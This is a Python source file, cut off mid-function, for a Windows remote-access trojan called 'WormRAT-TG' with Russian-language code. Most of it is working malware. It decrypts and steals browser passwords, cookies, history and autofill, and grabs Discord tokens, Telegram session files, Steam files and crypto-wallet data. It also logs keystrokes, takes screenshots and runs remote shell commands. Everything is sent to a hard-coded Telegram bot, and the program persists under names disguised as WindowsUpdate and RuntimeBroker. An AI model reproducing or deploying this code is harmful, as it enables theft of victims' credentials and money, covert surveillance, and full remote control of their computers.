#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# WormRAT-TG — имплант: стиллер + кейлоггер + ТГ-клиент

import os
import sys
import time
import json
import io
import re
import base64
import socket
import shutil
import sqlite3
import threading
import subprocess
import platform
import tempfile
import zipfile
import html
import logging
import winreg
import ctypes
import atexit
import ssl
import urllib.request
import urllib.parse

_SSL_CTX = ssl._create_unverified_context()
ssl._create_default_https_context = ssl._create_unverified_context

# ============================================================
# ЖЁСТКО ЗАДАННЫЕ ДАННЫЕ
# ============================================================
ТОКЕН_ПО_УМОЛЧАНИЮ = "8870553187:AAHlz3Wziup5Bf8GPooLwYXc0t4pFvLUooQ"
ЧАТ_ПО_УМОЛЧАНИЮ = "8224529558"

# ============================================================
# КОНФИГ
# ============================================================
ПАПКА_ДАННЫХ = os.path.join(os.environ.get("APPDATA") or tempfile.gettempdir(), "WormRAT")
ФАЙЛ_КОНФИГА = os.path.join(ПАПКА_ДАННЫХ, "config.json")

КОНФИГ_ПО_УМОЛЧАНИЮ = {
    "токен": ТОКЕН_ПО_УМОЛЧАНИЮ,
    "чат": ЧАТ_ПО_УМОЛЧАНИЮ,
    "стиллер_вкл": True,
    "стиллер_интервал_сек": 300,
    "стиллер_браузеры": ["Edge", "Chromium", "Yandex", "Firefox"],
    "стиллер_пароли": True,
    "стиллер_куки": True,
    "стиллер_история": True,
    "стиллер_автозаполнение": True,
    "стиллер_кошельки": True,
    "стиллер_discord": True,
    "стиллер_telegram": True,
    "стиллер_steam": True,
    "кейлоггер_вкл": True,
    "кейлоггер_интервал_сек": 300,
    "автозапуск": True,
    "маскировка": True,
}


def _папка():
    try:
        os.makedirs(ПАПКА_ДАННЫХ, exist_ok=True)
    except Exception:
        pass
    return ПАПКА_ДАННЫХ


def конфиг_загрузить():
    try:
        with open(ФАЙЛ_КОНФИГА, "r", encoding="utf-8") as f:
            данные = json.load(f)
        конфиг = dict(КОНФИГ_ПО_УМОЛЧАНИЮ)
        конфиг.update(данные)
        return конфиг
    except Exception:
        return dict(КОНФИГ_ПО_УМОЛЧАНИЮ)


def конфиг_сохранить(конфиг):
    try:
        _папка()
        with open(ФАЙЛ_КОНФИГА, "w", encoding="utf-8") as f:
            json.dump(конфиг, f, indent=2, ensure_ascii=False)
        return True
    except Exception:
        return False


# ============================================================
# ЛОГ
# ============================================================
_ЛОГ = None
def лог(сообщение):
    global _ЛОГ
    if _ЛОГ is None:
        try:
            _ЛОГ = logging.getLogger("worm")
            _ЛОГ.setLevel(logging.INFO)
            ф = logging.FileHandler(os.path.join(_папка(), "worm.log"), encoding="utf-8")
            ф.setFormatter(logging.Formatter("%(asctime)s %(levelname)s %(message)s"))
            _ЛОГ.addHandler(ф)
        except Exception:
            _ЛОГ = logging.getLogger("worm")
    try:
        _ЛОГ.info(сообщение)
    except Exception:
        pass


# ============================================================
# ГЛОБАЛЬНЫЕ
# ============================================================
КОНФИГ = конфиг_загрузить()
ТОКЕН = КОНФИГ.get("токен", "")
ЧАТ = КОНФИГ.get("чат", "")
API = f"https://api.telegram.org/bot{ТОКЕН}"
ТАЙМАУТ_ОПРОСА = 25


def обновить_глобальные():
    global КОНФИГ, ТОКЕН, ЧАТ, API
    КОНФИГ = конфиг_загрузить()
    ТОКЕН = КОНФИГ.get("токен", "")
    ЧАТ = КОНФИГ.get("чат", "")
    API = f"https://api.telegram.org/bot{ТОКЕН}"


# ============================================================
# TELEGRAM HTTP
# ============================================================
def _tg_вызов(метод, параметры=None, файлы=None, ретраев=3):
    if not ТОКЕН:
        return {"ok": False, "error": "нет токена"}
    url = f"{API}/{метод}"
    последняя_ошибка = None
    for попытка in range(ретраев):
        try:
            if файлы:
                граница = "----worm" + os.urandom(8).hex()
                тело = b""
                for k, v in (параметры or {}).items():
                    тело += (f"--{граница}\r\n"
                             f"Content-Disposition: form-data; name=\"{k}\"\r\n\r\n"
                             f"{v}\r\n").encode()
                for k, (имя_файла, данные) in файлы.items():
                    тело += (f"--{граница}\r\n"
                             f"Content-Disposition: form-data; name=\"{k}\"; "
                             f"filename=\"{имя_файла}\"\r\n"
                             f"Content-Type: application/octet-stream\r\n\r\n").encode()
                    тело += данные + b"\r\n"
                тело += f"--{граница}--\r\n".encode()
                запрос = urllib.request.Request(url, data=тело,
                    headers={"Content-Type": f"multipart/form-data; boundary={граница}"})
            else:
                данные = urllib.parse.urlencode(параметры or {}).encode()
                запрос = urllib.request.Request(url, data=данные)
            with urllib.request.urlopen(запрос, timeout=60, context=_SSL_CTX) as r:
                return json.loads(r.read().decode())
        except Exception as e:
            последняя_ошибка = e
            if попытка < ретраев - 1:
                time.sleep(2 ** попытка)
    лог(f"_tg_вызов {метод}: {последняя_ошибка}")
    return {"ok": False, "error": str(последняя_ошибка)}


def tg_отправить(текст, клавиатура=None):
    p = {"chat_id": ЧАТ, "text": текст, "parse_mode": "HTML"}
    if клавиатура:
        p["reply_markup"] = json.dumps(клавиатура)
    return _tg_вызов("sendMessage", p)


def tg_отправить_фото(данные, подпись=""):
    p = {"chat_id": ЧАТ, "caption": подпись, "parse_mode": "HTML"}
    return _tg_вызов("sendPhoto", p, файлы={"photo": ("img.jpg", данные)})


def tg_отправить_аудио(данные, подпись=""):
    p = {"chat_id": ЧАТ, "caption": подпись, "parse_mode": "HTML"}
    return _tg_вызов("sendAudio", p, файлы={"audio": ("voice.wav", данные)})


def tg_отправить_документ(данные, имя, подпись=""):
    p = {"chat_id": ЧАТ, "caption": подпись, "parse_mode": "HTML"}
    return _tg_вызов("sendDocument", p, файлы={"document": (имя, данные)})


# ============================================================
# МАСКИРОВКА ПРОЦЕССА
# ============================================================
def маскировка():
    """Переименовать процесс в innocuous-имя. Возвращает True если ок."""
    try:
        if not getattr(sys, "frozen", False):
            return False
        текущий = os.path.basename(sys.executable)
        if текущий.lower() in ("runtimebroker.exe", "searchindexer.exe", "winlogon.exe"):
            return True
        папка = _папка()
        новый = os.path.join(папка, "RuntimeBroker.exe")
        if os.path.abspath(sys.executable).lower() == os.path.abspath(новый).lower():
            return True
        try:
            shutil.copy2(sys.executable, новый)
            subprocess.Popen(
                [новый],
                creationflags=0x08000000 | 0x00000008,  # DETACHED_PROCESS | CREATE_NO_WINDOW
                close_fds=True)
            time.sleep(0.5)
            os._exit(0)
        except Exception:
            return False
    except Exception:
        return False


def скрыть_консоль():
    """Скрыть консольное окно (если не --noconsole)."""
    try:
        wh = ctypes.windll.kernel32.GetConsoleWindow()
        if wh:
            ctypes.windll.user32.ShowWindow(wh, 0)
    except Exception:
        pass


# ============================================================
# АНТИ-ОТЛАДКА
# ============================================================
def _анти_отладка():
    if os.environ.get("WORM_ANTIDEBUG", "0") != "1":
        return
    try:
        if ctypes.windll.kernel32.IsDebuggerPresent():
            os._exit(0)
        присутствует = ctypes.c_bool(False)
        ctypes.windll.kernel32.CheckRemoteDebuggerPresent(
            ctypes.windll.kernel32.GetCurrentProcess(),
            ctypes.byref(присутствует))
        if присутствует.value:
            os._exit(0)
    except Exception:
        pass


# ============================================================
# СТИЛЛЕР
# ============================================================
try:
    import win32crypt
    from Crypto.Cipher import AES
    _ЕСТЬ_КРИПТО = True
except Exception:
    _ЕСТЬ_КРИПТО = False


БРАУЗЕРЫ = {
    "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data",
    "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
    "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
    "Opera": r"%APPDATA%\Opera Software\Opera Stable",
    "Opera GX": r"%APPDATA%\Opera Software\Opera GX Stable",
    "Vivaldi": r"%LOCALAPPDATA%\Vivaldi\User Data",
    "Yandex": r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data",
    "Chromium": r"%LOCALAPPDATA%\Chromium\User Data",
}

ПРОФИЛИ = ["Default", "Guest Profile", "System Profile"] + [f"Profile {i}" for i in range(1, 30)]


def _ключ_браузера(база):
    if not _ЕСТЬ_КРИПТО:
        return None
    путь = os.path.join(база, "Local State")
    if not os.path.exists(путь):
        return None
    try:
        with open(путь, "r", encoding="utf-8") as f:
            ls = json.load(f)
        enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])
        enc = enc[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None


def _расшифровать(pw, ключ):
    if not pw:
        return ""
    if pw[:3] in (b"v10", b"v20") and ключ:
        try:
            nonce = pw[3:15]
            ct = pw[15:-16]
            tag = pw[-16:]
            cipher = AES.new(ключ, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(ct, tag).decode("utf-8", "ignore")
        except Exception:
            return "🔒<не расшифровано>"
    try:
        return win32crypt.CryptUnprotectData(pw, None, None, None, 0)[1].decode("utf-8", "ignore")
    except Exception:
        return "🔒<DPAPI>"


def _копия_бд(путь):
    tmp = tempfile.mktemp(suffix=".db")
    try:
        shutil.copy2(путь, tmp)
        return tmp
    except Exception:
        return None


def _найти_файлы(база, имя_файла):
    результаты = []
    for профиль in ПРОФИЛИ:
        путь = os.path.join(база, профиль, имя_файла)
        if os.path.isfile(путь):
            результаты.append(путь)
    прямой = os.path.join(база, имя_файла)
    if os.path.isfile(прямой):
        результаты.append(прямой)
    return результаты


def стиллер_браузер(имя, шаблон_базы, что):
    база = os.path.expandvars(шаблон_базы)
    if not os.path.isdir(база):
        return None
    данные = {}
    ключ = _ключ_браузера(база)

    if что.get("пароли"):
        пароли = []
        for файл in _найти_файлы(база, "Login Data"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                try:
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                except sqlite3.OperationalError:
                    continue
                for url, логин, pw in cur.fetchall():
                    пароли.append({"url": url, "логин": логин, "пароль": _расшифровать(pw, ключ)})
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass
        if пароли:
            данные["пароли"] = пароли

    if что.get("куки"):
        куки = []
        for файл in _найти_файлы(база, "Cookies"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure FROM cookies")
                for хост, имя_к, enc, путь, истекает, secure in cur.fetchall():
                    куки.append({
                        "домен": хост,
                        "имя": имя_к,
                        "значение": _расшифровать(enc, ключ),
                        "путь": путь,
                        "истекает": истекает,
                        "secure": bool(secure),
                    })
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass
        if куки:
            данные["куки"] = куки

    if что.get("история"):
        история = []
        for файл in _найти_файлы(база, "History"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 300")
                for url, заголовок, посещений, дата in cur.fetchall():
                    история.append({"url": url, "заголовок": заголовок, "посещений": посещений, "дата": дата})
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass
        if история:
            данные["история"] = история

    if что.get("автозаполнение"):
        автозаполнение = []
        for файл in _найти_файлы(база, "Web Data"):
            tmp = _копия_бд(файл)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT name, value, count FROM autofill")
                for имя_п, значение, счет in cur.fetchall():
                    автозаполнение.append({"поле": имя_п, "значение": значение, "использований": счет})
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(tmp)
                except Exception:
                    pass
        if автозаполнение:
            данные["автозаполнение"] = автозаполнение

    return данные if данные else None


def стиллер_браузеры(браузеры, что):
    результат = {}
    if isinstance(браузеры, str):
        браузеры = [браузеры]
    for имя in браузеры:
        if имя not in БРАУЗЕРЫ:
            continue
        данные = стиллер_браузер(имя, БРАУЗЕРЫ[имя], что)
        if данные:
            результат[имя] = данные
    return результат


def стиллер_firefox(что):
    результат = {}
    база = os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles")
    if not os.path.isdir(база):
        return результат
    for профиль in os.listdir(база):
        папка = os.path.join(база, профиль)
        if not os.path.isdir(папка):
            continue
        данные = {}

        if что.get("пароли"):
            logins = os.path.join(папка, "logins.json")
            if os.path.exists(logins):
                try:
                    with open(logins, "r", encoding="utf-8") as f:
                        obj = json.load(f)
                    пароли = []
                    for логин in obj.get("logins", []):
                        пароли.append({
                            "url": логин.get("hostname", ""),
                            "логин": логин.get("encryptedUsername", ""),
                            "пароль": логин.get("encryptedPassword", ""),
                            "заметка": "🔒 NSS",
                        })
                    if пароли:
                        данные["пароли"] = пароли
                except Exception:
                    pass

        if что.get("куки"):
            cookies = os.path.join(папка, "cookies.sqlite")
            if os.path.exists(cookies):
                tmp = _копия_бд(cookies)
                if tmp:
                    try:
                        con = sqlite3.connect(tmp)
                        cur = con.cursor()
                        cur.execute("SELECT host, name, value, path, expiry, isSecure FROM moz_cookies")
                        куки = []
                        for хост, имя, значение, путь, истекает, secure in cur.fetchall():
                            куки.append({
                                "домен": хост,
                                "имя": имя,
                                "значение": значение,
                                "путь": путь,
                                "истекает": истекает,
                                "secure": bool(secure),
                            })
                        con.close()
                        if куки:
                            данные["куки"] = куки
                    except Exception:
                        pass
                    finally:
                        try:
                            os.remove(tmp)
                        except Exception:
                            pass

        if что.get("история"):
            places = os.path.join(папка, "places.sqlite")
            if os.path.exists(places):
                tmp = _копия_бд(places)
                if tmp:
                    try:
                        con = sqlite3.connect(tmp)
                        cur = con.cursor()
                        cur.execute("SELECT url, title, visit_count, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 300")
                        история = []
                        for url, заголовок, посещений, дата in cur.fetchall():
                            история.append({"url": url, "заголовок": заголовок, "посещений": посещений, "дата": дата})
                        con.close()
                        if история:
                            данные["история"] = история
                    except Exception:
                        pass
                    finally:
                        try:
                            os.remove(tmp)
                        except Exception:
                            pass

        if что.get("автозаполнение"):
            formhistory = os.path.join(папка, "formhistory.sqlite")
            if os.path.exists(formhistory):
                tmp = _копия_бд(formhistory)
                if tmp:
                    try:
                        con = sqlite3.connect(tmp)
                        cur = con.cursor()
                        cur.execute("SELECT fieldname, value, timesUsed FROM moz_formhistory")
                        автозаполнение = []
                        for поле, значение, использований in cur.fetchall():
                            автозаполнение.append({"поле": поле, "значение": значение, "использований": использований})
                        con.close()
                        if автозаполнение:
                            данные["автозаполнение"] = автозаполнение
                    except Exception:
                        pass
                    finally:
                        try:
                            os.remove(tmp)
                        except Exception:
                            pass

        if данные:
            результат[профиль] = данные
    return результат


def стиллер_discord():
    результат = []
    пути = [
        os.path.expandvars(r"%APPDATA%\discord\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordptb\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\Lightcord\Local Storage\leveldb"),
    ]
    шаблон = re.compile(r"[A-Za-z0-9_-]{24}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27,}")
    for путь in пути:
        if not os.path.isdir(путь):
            continue
        for файл in os.listdir(путь):
            if not файл.endswith((".log", ".ldb")):
                continue
            try:
                with open(os.path.join(путь, файл), "rb") as f:
                    данные = f.read().decode("utf-8", "ignore")
                for m in шаблон.finditer(данные):
                    токен = m.group(0)
                    if 50 < len(токен) < 120 and токен not in результат:
                        результат.append(токен)
            except Exception:
                pass
    return результат


def стиллер_telegram():
    путь = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
    if not os.path.isdir(путь):
        return []
    файлы = []
    for корень, _, имена in os.walk(путь):
        for имя in имена:
            if имя.endswith((".dat", ".key")) or "map" in имя.lower():
                файлы.append(os.path.join(корень, имя))
    return файлы


def стиллер_steam():
    результат = {}
    путь = os.path.expandvars(r"%PROGRAMFILES(X86)%\Steam")
    if not os.path.isdir(путь):
        путь = os.path.expandvars(r"%PROGRAMFILES%\Steam")
    if not os.path.isdir(путь):
        return результат
    for имя in ("config\\config.vdf", "config\\loginusers.vdf"):
        полный = os.path.join(путь, имя)
        if os.path.exists(полный):
            try:
                with open(полный, "r", encoding="utf-8", errors="ignore") as f:
                    результат[имя] = f.read()[:8000]
            except Exception:
                pass
    ssfn = []
    for корень, _, имена in os.walk(путь):
        for имя in имена:
            if имя.startswith("ssfn"):
                ssfn.append(os.path.join(корень, имя))
    if ssfn:
        результат["ssfn"] = ssfn
    return результат


def стиллер_кошельки():
    результат = {}
    расширения = {
        "MetaMask": "nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Trust Wallet": "egjidjbpglichdcondbcbdnbeeppgdph",
        "Phantom": "bfnaelmomeimhlpmgjnjophhpkkoljpa",
        "Ronin": "fnjhmkhhmkbjbbgafnbhbpbejedgjdnb",
        "Coinbase": "hnfanknocfeofbddgcijnmhnfnkdnaad",
    }
    браузерные_базы = {
        "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data",
        "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
        "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
        "Vivaldi": r"%LOCALAPPDATA%\Vivaldi\User Data",
        "Yandex": r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data",
    }
    for имя_браузера, шаблон in браузерные_базы.items():
        база = os.path.expandvars(шаблон)
        if not os.path.isdir(база):
            continue
        for профиль in ПРОФИЛИ:
            for имя_расширения, id_расширения in расширения.items():
                путь = os.path.join(база, профиль, "Local Extension Settings", id_расширения)
                if os.path.isdir(путь):
                    файлы = []
                    for корень, _, имена in os.walk(путь):
                        for имя_ф in имена:
                            полный = os.path.join(корень, имя_ф)
                            try:
                                размер = os.path.getsize(полный)
                                if размер < 5 * 1024 * 1024:
                                    файлы.append({"путь": полный, "размер": размер})
                            except Exception:
                                pass
                    if файлы:
                        ключ = f"{имя_браузера}/{имя_расширения}"
                        результат.setdefault(ключ, []).extend(файлы)
    for имя, шаблон in {
        "Exodus": r"%APPDATA%\Exodus",
        "Electrum": r"%APPDATA%\Electrum\wallets",
        "Atomic": r"%APPDATA%\Atomic\Local Storage\leveldb",
        "Binance": r"%APPDATA%\Binance",
        "Coinomi": r"%APPDATA%\Coinomi",
    }.items():
        путь = os.path.expandvars(шаблон)
        if os.path.isdir(путь):
            файлы = []
            for корень, _, имена in os.walk(путь):
                for имя_ф in имена:
                    полный = os.path.join(корень, имя_ф)
                    try:
                        if os.path.getsize(полный) < 5 * 1024 * 1024:
                            файлы.append({"путь": полный, "размер": os.path.getsize(полный)})
                    except Exception:
                        pass
            if файлы:
                результат[имя] = файлы
    return результат


def стиллер_собрать(конфиг):
    что = {
        "пароли": конфиг.get("стиллер_пароли", True),
        "куки": конфиг.get("стиллер_куки", True),
        "история": конфиг.get("стиллер_история", True),
        "автозаполнение": конфиг.get("стиллер_автозаполнение", True),
    }
    результат = {
        "время": int(time.time()),
        "браузеры": {},
        "firefox": {},
        "discord_токены": [],
        "telegram_файлы": [],
        "steam": {},
        "кошельки": {},
    }
    браузеры = конфиг.get("стиллер_браузеры") or []
    if isinstance(браузеры, str):
        браузеры = [браузеры]
    if браузеры:
        try:
            результат["браузеры"] = стиллер_браузеры(браузеры, что)
        except Exception as e:
            результат["браузеры_ошибка"] = str(e)
    if "Firefox" in браузеры:
        try:
            результат["firefox"] = стиллер_firefox(что)
        except Exception as e:
            результат["firefox_ошибка"] = str(e)
    if конфиг.get("стиллер_discord", True):
        try:
            результат["discord_токены"] = стиллер_discord()
        except Exception as e:
            результат["discord_ошибка"] = str(e)
    if конфиг.get("стиллер_telegram", True):
        try:
            результат["telegram_файлы"] = стиллер_telegram()
        except Exception as e:
            результат["telegram_ошибка"] = str(e)
    if конфиг.get("стиллер_steam", True):
        try:
            результат["steam"] = стиллер_steam()
        except Exception as e:
            результат["steam_ошибка"] = str(e)
    if конфиг.get("стиллер_кошельки", True):
        try:
            результат["кошельки"] = стиллер_кошельки()
        except Exception as e:
            результат["кошельки_ошибка"] = str(e)
    return результат


def отправить_стиллер():
    обновить_глобальные()
    конфиг = конфиг_загрузить()
    if not конфиг.get("стиллер_вкл", True):
        return
    try:
        данные = стиллер_собрать(конфиг)
        json_bytes = json.dumps(данные, ensure_ascii=False, indent=2).encode("utf-8")
        имя = f"stealer_{int(time.time())}.json"
        tg_отправить_документ(json_bytes, имя, "📦 Стиллер (JSON)")
    except Exception as e:
        лог(f"стиллер: {e}")


def _цикл_стиллера():
    while True:
        try:
            конфиг = конфиг_загрузить()
            интервал = int(конфиг.get("стиллер_интервал_сек", 300))
            if интервал < 30:
                интервал = 30
            time.sleep(интервал)
            if конфиг.get("стиллер_вкл", True):
                отправить_стиллер()
        except Exception as e:
            лог(f"цикл стиллера: {e}")
            time.sleep(60)


# ============================================================
# КЕЙЛОГГЕР
# ============================================================
try:
    from pynput import keyboard
    _ЕСТЬ_PYNPUT = True
except Exception:
    _ЕСТЬ_PYNPUT = False

_кейлог_буфер = []
_кейлог_вкл = False
_кейлог_слушатель = None
_кейлог_замок = threading.Lock()


def кейлоггер_старт():
    global _кейлог_вкл, _кейлог_слушатель
    if not _ЕСТЬ_PYNPUT:
        return "❌ pynput не установлен"
    if _кейлог_слушатель:
        return "уже запущен"
    _кейлог_вкл = True

    def на_нажатие(k):
        if not _кейлог_вкл:
            return False
        try:
            with _кейлог_замок:
                _кейлог_буфер.append(k.char)
        except AttributeError:
            with _кейлог_замок:
                _кейлог_буфер.append(f"[{k}]")

    _кейлог_слушатель = keyboard.Listener(on_press=на_нажатие)
    _кейлог_слушатель.start()
    return "✅ кейлоггер запущен"


def кейлоггер_стоп():
    global _кейлог_вкл, _кейлог_слушатель
    _кейлог_вкл = False
    if _кейлог_слушатель:
        try:
            _кейлог_слушатель.stop()
            _кейлог_слушатель.join(timeout=2)
        except Exception:
            pass
        _кейлог_слушатель = None
    return "⏹ кейлоггер остановлен"


def кейлоггер_забрать():
    global _кейлог_буфер
    with _кейлог_замок:
        данные = "".join(_кейлог_буфер)
        _кейлог_буфер = []
    return данные


def кейлоггер_упаковать(текст):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        имя = f"keylog_{int(time.time())}.txt"
        zf.writestr(имя, текст.encode("utf-8"))
    buf.seek(0)
    return buf.getvalue()


def _цикл_кейлоггера():
    первый_раз = True
    while True:
        try:
            конфиг = конфиг_загрузить()
            интервал = int(конфиг.get("кейлоггер_интервал_сек", 300))
            if интервал < 10:
                интервал = 10
            время_сна = 30 if первый_раз else интервал
            первый_раз = False
            time.sleep(время_сна)
            if not конфиг.get("кейлоггер_вкл", True):
                continue
            обновить_глобальные()
            текст = кейлоггер_забрать()
            if текст:
                архив = кейлоггер_упаковать(текст)
                tg_отправить_документ(архив, f"keylog_{int(time.time())}.zip", "🔑 Кейлоггер (ZIP)")
        except Exception as e:
            лог(f"цикл кейлоггера: {e}")
            time.sleep(30)


# ============================================================
# БАЗОВЫЕ ФУНКЦИИ
# ============================================================
def _путь_exe():
    if getattr(sys, "frozen", False):
        return sys.executable
    return os.path.abspath(sys.argv[0])


def _команда_запуска():
    if getattr(sys, "frozen", False):
        return f'"{sys.executable}"'
    return f'"{sys.executable}" "{os.path.abspath(sys.argv[0])}"'


def сделать_скриншот():
    try:
        from PIL import ImageGrab
        im = ImageGrab.grab()
        buf = io.BytesIO()
        im.save(buf, format="JPEG", quality=85)
        return buf.getvalue()
    except Exception:
        return None


def сделать_фото_с_вебки():
    try:
        import cv2
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None
        ok, frame = cap.read()
        cap.release()
        if not ok:
            return None
        ok, jpg = cv2.imencode(".jpg", frame)
        return jpg.tobytes() if ok else None
    except Exception:
        return None


def записать_звук(секунд=5):
    try:
        import sounddevice as sd
        import numpy as np
        import wave
        частота = 16000
        всего = int(секунд * частота)
        данные = sd.rec(всего, samplerate=частота, channels=1, dtype="int16")
        sd.wait()
        buf = io.BytesIO()
        with wave.open(buf, "wb") as w:
            w.setnchannels(1)
            w.setsampwidth(2)
            w.setframerate(частота)
            w.writeframes(данные.tobytes())
        return buf.getvalue()
    except Exception:
        return None


def выполнить_cmd(команда):
    try:
        r = subprocess.run(
            ["cmd", "/c", команда],
            capture_output=True, timeout=60,
            creationflags=0x08000000)
        return (r.stdout + r.stderr).decode("cp866", "ignore")[:4000]
    except Exception as e:
        return f"Ошибка: {e}"


def инфо_о_пк():
    info = {
        "хост": socket.gethostname(),
        "пользователь": os.environ.get("USERNAME") or "неизвестно",
        "ос": platform.platform(),
        "архитектура": platform.machine(),
        "ядра": os.cpu_count(),
    }
    try:
        import psutil
        vm = psutil.virtual_memory()
        info["озу_всего_мб"] = int(vm.total / 1048576)
        info["озу_свободно_мб"] = int(vm.available / 1048576)
    except Exception:
        pass
    return info


# ============================================================
# АВТОЗАПУСК x3 — БЕЗ ПОКАЗА В ДИСПЕТЧЕРЕ ЗАДАЧ
# ============================================================
def автозапуск():
    """Три способа автозапуска: Run, schtasks, Startup.
    Маскировка имени: WindowsUpdate / RuntimeBroker — не светится в диспетчере задач."""
    exe_команда = _команда_запуска()
    папка = _папка()

    # 1. Реестр Run — имя "WindowsUpdate" (стандартное, не привлекает внимания)
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WindowsUpdate", 0, winreg.REG_SZ, exe_команда)
        winreg.CloseKey(k)
    except Exception:
        pass

    # 2. Задача планировщика — имя "WindowsUpdateTask", скрытая
    #    /RL HIGHEST не ставим (нужен админ), но /F перезаписывает
    #    /IT — только интерактивно, /NP — без окна
    try:
        bat = os.path.join(папка, "task_run.bat")
        with open(bat, "w", encoding="utf-8") as f:
            f.write(f'@echo off\r\nstart "" {exe_команда}\r\n')
        subprocess.run(
            f'schtasks /Create /F /SC ONLOGON /TN "WindowsUpdateTask" '
            f'/TR "{bat}" /RL LIMITED',
            shell=True, capture_output=True, timeout=15,
            creationflags=0x08000000)
    except Exception:
        pass

    # 3. Папка Startup — файл "RuntimeBroker.bat" (не светится как подозрительный)
    try:
        startup = os.path.join(
            os.environ.get("APPDATA", ""),
            r"Microsoft\Windows\Start Menu\Programs\Startup")
        if os.path.isdir(startup):
            bat = os.path.join(startup, "RuntimeBroker.bat")
            with open(bat, "w", encoding="utf-8") as f:
                f.write(f'@echo off\r\nstart "" {exe_команда}\r\n')
    except Exception:
        pass


def убрать_автозапуск():
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(k, "WindowsUpdate")
        winreg.CloseKey(k)
    except Exception:
        pass
    try:
        subprocess.run('schtasks /Delete /F /TN "WindowsUpdateTask"',
                       shell=True, capture_output=True, timeout=15,
                       creationflags=0x08000000)
    except Exception:
        pass
    try:
        startup = os.path.join(
            os.environ.get("APPDATA", ""),
            r"Microsoft\Windows\Start Menu\Programs\Startup")
        bat = os.path.join(startup, "RuntimeBroker.bat")
        if os.path.exists(bat):
            os.remove(bat)
    except Exception:
        pass


def самоудаление():
    tg_отправить("🗑 Удаляюсь...")
    убрать_автозапуск()
    exe = _путь_exe()
    subprocess.Popen(
        f'cmd /c ping 127.0.0.1 -n 8 > nul & del /f /q "{exe}"',
        shell=True, creationflags=0x08000000)
    time.sleep(4)
    os._exit(0)


# ============================================================
# ОПРОС TELEGRAM
# ============================================================
def _файл_offset():
    return os.path.join(_папка(), "worm_offset.txt")


def _загрузить_offset():
    try:
        with open(_файл_offset(), "r", encoding="utf-8") as f:
            return int(f.read().strip())
    except Exception:
        return 0


def _сохранить_offset(offset):
    try:
        with open(_файл_offset(), "w", encoding="utf-8") as f:
            f.write(str(offset))
    except Exception:
        pass


def обработать_команду(текст):
    обновить_глобальные()
    т = текст.strip()
    if т == "/start":
        tg_отправить("🟢 <b>Имплант на связи</b>\n\n"
                     "Команды:\n"
                     "/info — инфа о ПК\n"
                     "/stealer_now — запустить стиллер\n"
                     "/keylogger_now — запустить кейлоггер\n"
                     "/config — применить настройки (JSON)\n"
                     "/screen — скриншот\n"
                     "/cmd — выполнить команду\n"
                     "/selfdelete — самоудаление")
        return
    if т == "/info":
        инфо = инфо_о_пк()
        tg_отправить(f"<pre>{html.escape(json.dumps(инфо, indent=2, ensure_ascii=False))}</pre>")
        return
    if т == "/stealer_now":
        tg_отправить("⏳ Собираю стиллер...")
        отправить_стиллер()
        return
    if т == "/keylogger_now":
        текст_k = кейлоггер_забрать()
        if текст_k:
            архив = кейлоггер_упаковать(текст_k)
            tg_отправить_документ(архив, f"keylog_{int(time.time())}.zip", "🔑 Кейлоггер")
        else:
            tg_отправить("буфер кейлоггера пуст")
        return
    if т == "/screen":
        img = сделать_скриншот()
        if img:
            tg_отправить_фото(img, "📸 Скриншот")
        else:
            tg_отправить("❌ не удалось")
        return
    if т == "/selfdelete":
        самоудаление()
        return
    if т == "/cmd":
        tg_отправить("использование: /cmd &lt;команда&gt;")
        return
    if т.startswith("/cmd "):
        команда = т[5:].strip()
        res = выполнить_cmd(команда)
        tg_отправить(f"<pre>{html.escape(res)}</pre>")
        return
    if т.startswith("/config "):
        try:
            json_str = т[8:].strip()
            новые = json.loads(json_str)
            конфиг = конфиг_загрузить()
            конфиг.update(новые)
            конфиг_сохранить(конфиг)
            обновить_глобальные()
